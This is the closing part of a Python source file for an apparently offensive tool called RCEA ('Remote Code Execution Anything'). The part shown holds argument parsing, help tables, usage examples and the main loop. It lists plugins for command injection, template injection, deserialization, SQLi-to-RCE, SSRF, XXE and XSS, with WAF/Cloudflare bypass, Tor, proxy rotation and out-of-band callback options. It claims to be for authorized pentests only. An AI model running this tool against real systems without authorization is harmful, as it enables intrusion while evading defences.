    parser.add_argument("--oob-host", help="OOB callback host (e.g. x.interact.sh)")
    parser.add_argument("--user-agent", help="Custom User-Agent")
    parser.add_argument("--header", action="append", default=[],
                        help="Custom header (Key: Value), repeatable")
    parser.add_argument("--cookie", action="append", default=[],
                        help="Cookie (k=v), repeatable")
    parser.add_argument("--log", help="Log file")
    parser.add_argument("--output-json", help="JSON report path")
    parser.add_argument("--output-csv", help="CSV report path")
    parser.add_argument("--output-md", help="Markdown report path")
    parser.add_argument("--db", help="SQLite state DB path (resume support)")
    parser.add_argument("--resume", action="store_true", help="Resume from state DB")
    parser.add_argument("--max-output-bytes", type=int, default=200_000)
    parser.add_argument("--follow-redirects", action="store_true")
    parser.add_argument("--method", choices=["GET", "POST", "PUT", "PATCH", "DELETE"], default="GET", help="HTTP method for plugin detect/exploit")
    parser.add_argument("--extra-field", action="append", default=[], help="Extra form field (k=v), repeatable (e.g. Submit=Submit)")
    parser.add_argument("--json-body", help="JSON body for POST/PUT/PATCH (overrides --extra-field)")
    parser.add_argument("--content-type", help="Override Content-Type header")
    parser.add_argument("--verbose", "-v", action="store_true", help="Print each HTTP request")
    parser.add_argument("--max-retries", type=int, default=4, help="Retry attempts on WAF block (default: 4)")
    parser.add_argument("--max-backoff", type=float, default=60.0, help="Max backoff seconds (default: 60)")
    parser.add_argument("--proxy-file", help="File with proxy list (one per line)")
    parser.add_argument("--no-adaptive", action="store_true", help="Disable adaptive rate limiting")
    parser.add_argument("--plugin", help="Force run only this plugin (see --list-plugins)")
    parser.add_argument("--list-plugins", action="store_true", help="List available plugins and exit")
    parser.add_argument("--version", action="version", version=f"RCEA {VERSION}")
    return parser.parse_args()


def apply_config(args):
    CONFIG.proxy = args.proxy
    CONFIG.tor = args.tor
    CONFIG.delay = args.delay
    CONFIG.rate_limit_per_sec = args.rate_limit
    CONFIG.threads = args.threads
    CONFIG.timeout = args.timeout
    CONFIG.evasion = args.evasion
    CONFIG.oob_host = args.oob_host
    CONFIG.user_agent = args.user_agent
    CONFIG.log_file = args.log
    CONFIG.output_json = args.output_json
    CONFIG.output_csv = args.output_csv
    CONFIG.output_md = args.output_md
    CONFIG.db_path = args.db
    CONFIG.resume = args.resume
    CONFIG.max_output_bytes = args.max_output_bytes
    CONFIG.follow_redirects = args.follow_redirects
    CONFIG.verbose = args.verbose
    CONFIG.plugin = getattr(args, "plugin", None)
    CONFIG.method = args.method
    CONFIG.extra_fields = {}
    for ef in args.extra_field:
        if "=" in ef:
            k, v = ef.split("=", 1)
            CONFIG.extra_fields[k.strip()] = v.strip()
    CONFIG.json_body = args.json_body
    CONFIG.content_type = args.content_type
    CONFIG.max_retries = args.max_retries
    CONFIG.max_backoff = args.max_backoff
    CONFIG.adaptive_rate = not args.no_adaptive
    if args.proxy_file and os.path.isfile(args.proxy_file):
        with open(args.proxy_file, encoding="utf-8") as fh:
            CONFIG.proxy_list = [l.strip() for l in fh if l.strip()]
            CONFIG.proxy_file = args.proxy_file

    for h in args.header:
        if ":" in h:
            k, v = h.split(":", 1)
            CONFIG.custom_headers[k.strip()] = v.strip()
    for c in args.cookie:
        if "=" in c:
            k, v = c.split("=", 1)
            CONFIG.cookies[k.strip()] = v.strip()


def banner():
    console.print(Panel.fit(
        f"[bold cyan]WST — Wolfmask Security Team[/bold cyan]\n"
        f"[bold red]RCEA v{VERSION} — Remote Code Execution Anything[/bold red]\n"
        f"[dim]Authorized pentest / lab / CTF only.[/dim]",
        border_style="cyan"
    ))

def print_help():
    from rich import box

    console.print(Panel.fit(
        f"[bold cyan]RCEA v{VERSION} — Remote Code Execution Anything[/bold cyan]\n"
        f"[dim]Wolfmask Security Team — Authorized pentest / lab / CTF only[/dim]",
        border_style="cyan"
    ))

    t = Table(title="Built-in Plugins", box=box.SIMPLE,
              show_header=True, header_style="bold magenta")
    t.add_column("Plugin", style="cyan", width=10)
    t.add_column("Vector", style="yellow", width=20)
    t.add_column("Description", style="white")
    for name, vec, desc in [
        ("cmdinj", "cmd_injection",    "GET/POST/JSON/header command injection"),
        ("eval",   "eval",             "Python/PHP/Node/Ruby/Java eval injection"),
        ("ssti",   "ssti",             "Jinja2/Twig/Freemarker/SpEL/Velocity"),
        ("lfi",    "lfi",              "Path traversal → log poisoning RCE"),
        ("sqli",   "sqli",             "MySQL/MSSQL/Postgres → RCE"),
        ("deser",  "deser",            "Python pickle / Java / PHP deserialization"),
        ("ssrf",   "ssrf",             "Internal probe, metadata, gopher/dict"),
        ("xxe",    "xxe",              "XML external entity file read / OOB"),
        ("xss",    "xss",              "Reflected XSS detection (raw reflection)"),
    ]:
        t.add_row(name, vec, desc)
    console.print(t)

    t2 = Table(title="Common Flags", box=box.SIMPLE,
               show_header=True, header_style="bold magenta")
    t2.add_column("Flag", style="cyan", width=32)
    t2.add_column("Description", style="white")

    def section(name):
        t2.add_row(f"[bold yellow]── {name} ──[/bold yellow]", "")

    section("Target")
    for flag, desc in [
        ("-u, --url <URL>",              "Target URL (single target)"),
        ("-l, --targets-file <FILE>",    "Multi-target dari file (1 URL/baris)"),
        ("--int, --interactive",         "Mode interaktif (input URL manual)"),
    ]:
        t2.add_row(flag, desc)

    section("Scanning")
    for flag, desc in [
        ("--plugin <NAME>",              "Paksa plugin tertentu"),
        ("--plugins <LIST>",             "Comma-separated plugin list"),
        ("-e, --endpoint <PATH>",        "Endpoint spesifik (mis. /ping)"),
        ("-p, --param <NAME>",           "Parameter yang di-inject (default: host)"),
        ("--ewf, --end-wordlist-file",   "Wordlist endpoint file"),
        ("--threads <N>",                "Parallel target (default: 1)"),
        ("--timeout <SEC>",              "HTTP timeout (default: 8)"),
    ]:
        t2.add_row(flag, desc)

    section("Request")
    for flag, desc in [
        ("--method <METHOD>",            "GET | POST | PUT | PATCH | DELETE (default: GET)"),
        ("--extra-field <k=v>",          "Extra form field, repeatable (e.g. Submit=Submit)"),
        ("--json-body <JSON>",           "JSON body for POST/PUT/PATCH (overrides form)"),
        ("--content-type <CT>",          "Override Content-Type header"),
    ]:
        t2.add_row(flag, desc)

    section("Network / WAF")
    for flag, desc in [
        ("--proxy <URL>",                "HTTP/SOCKS proxy"),
        ("--tor",                        "Pakai Tor (socks5h://127.0.0.1:9050)"),
        ("--proxy-file <FILE>",          "File with proxy list (1 per line)"),
        ("--delay <SEC>",                "Delay antar request"),
        ("--rate-limit <N>",             "Limit request/detik"),
        ("--no-adaptive",                "Disable adaptive rate limiting"),
        ("--max-retries <N>",            "Retry attempts on WAF block (default: 4)"),
        ("--max-backoff <SEC>",          "Max backoff seconds (default: 60)"),
        ("--evasion <PROFILE>",          "stealth | balanced | aggressive"),
        ("--oob-host <HOST>",            "OOB callback host (interact.sh / self-hosted)"),
        ("--user-agent <UA>",            "Custom User-Agent"),
        ("--header <K: V>",              "Custom header (repeatable)"),
        ("--cookie <k=v>",               "Cookie (repeatable)"),
        ("--follow-redirects",           "Ikuti redirect"),
    ]:
        t2.add_row(flag, desc)

    section("Output / State")
    for flag, desc in [
        ("--log <FILE>",                 "Log file"),
        ("--output-json <FILE>",         "JSON report"),
        ("--output-csv <FILE>",          "CSV report"),
        ("--output-md <FILE>",           "Markdown report"),
        ("--db <FILE>",                  "SQLite state DB (resume support)"),
        ("--resume",                     "Resume dari state DB"),
        ("--max-output-bytes <N>",       "Batas output shell (default: 200000)"),
    ]:
        t2.add_row(flag, desc)

    section("Misc")
    for flag, desc in [
        ("--list-plugins",               "List available plugins and exit"),
        ("-v, --verbose",                "Print tiap HTTP request"),
        ("--version",                    "Tampilkan versi"),
        ("-h, --help",                   "Tampilkan help ini"),
    ]:
        t2.add_row(flag, desc)

    console.print(t2)

    console.print(Panel(
        "[bold green]Quick Examples[/bold green]\n"
        "[cyan]# scan single target, semua plugin[/cyan]\n"
        "python rcea.py -u http://127.0.0.1:5000\n\n"
        "[cyan]# paksa plugin eval aja[/cyan]\n"
        "python rcea.py -u http://127.0.0.1:5000 --plugin eval -v\n\n"
        "[cyan]# mode interaktif[/cyan]\n"
        "python rcea.py --int\n\n"
        "[cyan]# multi-target dari file + JSON report[/cyan]\n"
        "python rcea.py -l targets.txt --output-json out.json\n\n"
        "[cyan]# SSRF + OOB callback[/cyan]\n"
        "python rcea.py -u http://target --plugin ssrf --oob-host abc.interact.sh\n\n"
        "[cyan]# XXE file read[/cyan]\n"
        "python rcea.py -u http://target --plugin xxe\n\n"
        "[cyan]# XSS reflected[/cyan]\n"
        "python rcea.py -u http://target --plugin xss -v\n\n"
        "[cyan]# DVWA command injection (POST form)[/cyan]\n"
        "python rcea.py -u http://dvwa.local/vulnerabilities/exec/ \\\n"
        "  --plugin cmdinj --method POST --param ip \\\n"
        "  --extra-field Submit=Submit -v\n\n"
        "[cyan]# API JSON command injection[/cyan]\n"
        "python rcea.py -u http://api.local/api/exec \\\n"
        "  --plugin cmdinj --method POST --param cmd \\\n"
        "  --json-body '{\"host\":\"x\",\"cmd\":\"y\"}' -v\n\n"
        "[cyan]# bypass WAF / Cloudflare[/cyan]\n"
        "python rcea.py -u https://target.com --evasion stealth --max-retries 6\n\n"
        "[cyan]# manual cf_clearance + proxy rotasi[/cyan]\n"
        "python rcea.py -u https://target.com \\\n"
        "  --cookie cf_clearance=xxx --user-agent 'Mozilla/5.0 ...' \\\n"
        "  --proxy-file proxies.txt --evasion stealth",
        border_style="green",
        expand=False,
    ))

    console.print(Panel.fit(
        "[bold red]⚠ Authorized pentest only[/bold red]\n"
        "[dim]Penggunaan tanpa izin tertulis = ilegal. Penulis tidak bertanggung jawab.[/dim]",
        border_style="red"
    ))

def list_plugins():
    """Short plugin list — untuk --list-plugins."""
    t = Table(title="Available Plugins", show_header=True, header_style="bold magenta")
    t.add_column("Name", style="cyan", width=10)
    t.add_column("Vector", style="yellow", width=20)
    for P in PLUGINS:
        t.add_row(P.name, P.vector)
    console.print(t)

def install_signal_handler():
    def handler(signum, frame):
        console.print("\n[yellow][!] SIGINT — saving state and exiting...[/yellow]")
        STOP_EVENT.set()
        if STATE_DB:
            STATE_DB.close()
        LOG.close()
        sys.exit(130)
    signal.signal(signal.SIGINT, handler)


# ============================================================================
# MAIN
# ============================================================================

def main():
    global LOG, STATE_DB

    args = parse_args()

    if args.help:
        print_help()
        sys.exit(0)
    
    apply_config(args)

    LOG = Logger(CONFIG.log_file)

    if CONFIG.db_path:
        STATE_DB = StateDB(CONFIG.db_path)

    install_signal_handler()
    banner()

    if getattr(args, "list_plugins", False):
      list_plugins()
      sys.exit(0)

    plugin_names = args.plugins.split(",") if args.plugins else None

    if args.interactive:
        interactive_mode()
    elif args.url:
      run_target_flow(args.url, endpoint=args.endpoint,
                      param=args.param, wordlist=args.wordlist,
                      plugin=getattr(args, "plugin", None))
    elif args.targets_file:
        targets = [
            l.strip() for l in open(args.targets_file, encoding="utf-8")
            if l.strip() and not l.startswith("#")
        ]
        scan_multi(targets, plugin_names)
    elif CONFIG.resume and STATE_DB:
        console.print("[yellow][!] Resume mode — processing queue...[/yellow]")
        while True:
            q = STATE_DB.pop_queue()
            if not q:
                break
            scan_target(q["target"], plugin_names)
            STATE_DB.mark_done(q["id"])
    else:
        console.print("[red][!] No target given. Use -u, -l, --interactive, or --resume.[/red]")
        sys.exit(2)

    # reports
    if CONFIG.output_json:
        REPORTER.to_json(CONFIG.output_json)
        console.print(f"[green][+] JSON report: {CONFIG.output_json}[/green]")
    if CONFIG.output_csv:
        REPORTER.to_csv(CONFIG.output_csv)
        console.print(f"[green][+] CSV report: {CONFIG.output_csv}[/green]")
    if CONFIG.output_md:
        REPORTER.to_md(CONFIG.output_md)
        console.print(f"[green][+] MD report: {CONFIG.output_md}[/green]")

    REPORTER.print_table()

    if STATE_DB:
        STATE_DB.close()
    LOG.close()

    if REPORTER.findings:
        sys.exit(0)   # vuln found
    sys.exit(3)       # no vuln


if __name__ == "__main__":
    main()
